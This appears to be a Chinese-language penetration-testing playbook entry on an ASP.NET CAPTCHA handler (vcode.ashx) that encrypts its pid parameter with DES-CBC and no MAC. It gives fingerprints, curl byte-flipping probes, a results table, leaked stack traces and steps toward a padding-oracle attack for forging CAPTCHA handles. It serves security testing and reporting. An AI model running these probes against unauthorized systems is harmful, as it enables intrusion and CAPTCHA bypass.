# ASP.NET vcode.ashx DES-CBC 无 MAC → 详细异常泄露 + padding oracle

## 0. 适用指纹

响应里出现下面任一特征即可按本条目打：

- URL 形态 `*.ashx?pid=<80 位 hex>`、`*.ashx?code=`
- 500 页面是 ASP.NET 黄屏（YSOD），正文含 `异常详细信息:` / `Exception Details:`、`版本信息: Microsoft .NET Framework 版本:`
- 堆栈里出现自研命名空间 + `CryptoHelper.DES_Decrypt` / `VCodeHandler.DecryptString` 之类
- `Server: Microsoft-IIS/*`、`X-AspNet-Version: 2.0.50727`

## 1. 前置条件

- 无需任何凭据、无 Cookie。
- 需要一个**服务端真实签发的密文 pid**：由同一产品线的业务接口返回（注册/购物车/找回密码处的取验证码接口通常会给完整 URL）。
  本例：`GET https://<业务站>/mall/verify/shopcartcode?r=1&lan=en` → `{"Status":2400000,"Data":"https://<验证码服务>/vcode.ashx?pid=<80位hex>"}`
- 应用 `customErrors` 处于关闭/Off（默认开发配置），否则只会看到通用错误页。

## 2. 复现步骤（curl，全部只读）

```bash
VC="https://<验证码服务>"          # 例：enverifycode 域名
PID="<80位hex，来自业务接口 Data 字段>"

# ① 基线：合法密文 → 出图
curl -sk "$VC/vcode.ashx?pid=$PID" -o /dev/null \
     -w '%{http_code} %{content_type} %{size_download}\n'
# 期望: 200 image/x-png  ~4000-5000

# ② 末字节翻转 → 破坏末块 PKCS7 padding
BAD_LAST="${PID%??}$(printf '%02X' $(( 0x${PID: -2} ^ 0xFF )))"
curl -sk "$VC/vcode.ashx?pid=$BAD_LAST" -o last.html \
     -w '%{http_code} %{size_download}\n'
# 期望: 500 4683 且 last.html 含 CryptographicException「不正确的数据」

# ③ 第 0 字节翻转（前序块，末块 padding 不变）→ 解密成功、解析失败
BAD_FIRST="$(printf '%02X' $(( 0x${PID:0:2} ^ 0xFF )))${PID:2}"
curl -sk "$VC/vcode.ashx?pid=$BAD_FIRST" -o first.html \
     -w '%{http_code} %{size_download}\n'
# 期望: 500 3391，异常类型 = System.IndexOutOfRangeException

# ④ 阴性对照：随机密文
RAND=$(openssl rand -hex 40 | tr 'a-f' 'A-F')
curl -sk "$VC/vcode.ashx?pid=$RAND" -o rand.html \
     -w '%{http_code} %{size_download}\n'
# 期望: 500 4683 CryptographicException（与 ② 同类）
```

判读表：

| 变体 | HTTP | 长度 | 异常类型 | 结论 |
|---|---|---|---|---|
| 原样 pid | 200 | 4-5KB | — | 密文有效，出图 |
| 末字节 ^0xFF | 500 | 4683 | CryptographicException「不正确的数据」 | padding 校验失败 ⇒ 存在 PKCS7 校验 |
| 第 0 字节 ^0xFF | 500 | 3391 | IndexOutOfRangeException | 解密通过（无 MAC）⇒ CBC 结构、可篡改 |
| 随机 40B hex | 500 | 4683 | CryptographicException | 阴性对照成立 |

②与③长度/异常类型稳定可区分 ⇒ padding oracle 的观测条件成立。

## 3. 泄露到的信息（实测样例）

```
异常详细信息: System.Security.Cryptography.CryptographicException: 不正确的数据。

[Stack Trace]
System.Security.Cryptography.CryptographicException.ThrowCryptogaphicException(Int32 hr) +33
ND.Web.UI.WebControl.CryptoHelper.DES_Decrypt(String <参数2>, String key) +257
ND.Web.UI.WebControl.VerifyCode.VCodeHandler.DecryptString(String text) +43
ND.Web.UI.WebControl.VerifyCode.VCodeHandler.ProcessRequest(HttpContext context) +419

版本信息: Microsoft .NET Framework 版本:2.0.50727.8964; ASP.NET 版本:2.0.50727.8962
```

价值：确认算法（DES-CBC）、确认无 HMAC、拿到内部类/方法名与行内偏移，可用于后续定向审计与本地重实现。

## 4. 向 padding oracle 推进（可选，需授权 + 限速评估）

- 结构判断：pid 为 40 字节 = 5 个 DES 块（8 字节/块）；翻转第 N 块字节只影响第 N+1 块的明文与 padding。
- 经典做法：保持末块之外不变，遍历倒数第二块字节，使末块 padding 变成 0x01/0x02…，用"CryptographicException vs 其他异常/200"作为命中信号，逐字节恢复明文。
- 成本：单块 ≤ 256×8 次请求，全量 4~5 块约 4000+ 次；实测目标有边缘限速，全量利用不建议在真实目标上跑，建议只做 1~2 字节的可行性证明后转报告。
- 能解出 pid 明文后，可进一步判断 pid 里是否含可预测字段（时间戳、自增 ID），从而伪造任意验证码句柄。

## 5. 失败/误判排查

- 500 页面只有「Runtime Error」→ customErrors 已开，信息泄露不成立；padding oracle 需要另找差分信号（状态码/响应时间），通常不可用。
- 随机 hex 也返回图片 → pid 不是密文，是签名串或纯 ID，本条目不适用。
- 合法 pid 也 500 → 业务接口签发的 pid 已过期/绑定会话，用最新签发的重试。
- 末字节翻转 500 但前序块翻转也 500 **且长度相同、异常相同** → 说明在进入解密前就做了格式校验（如长度/字符集），oracle 不成立。
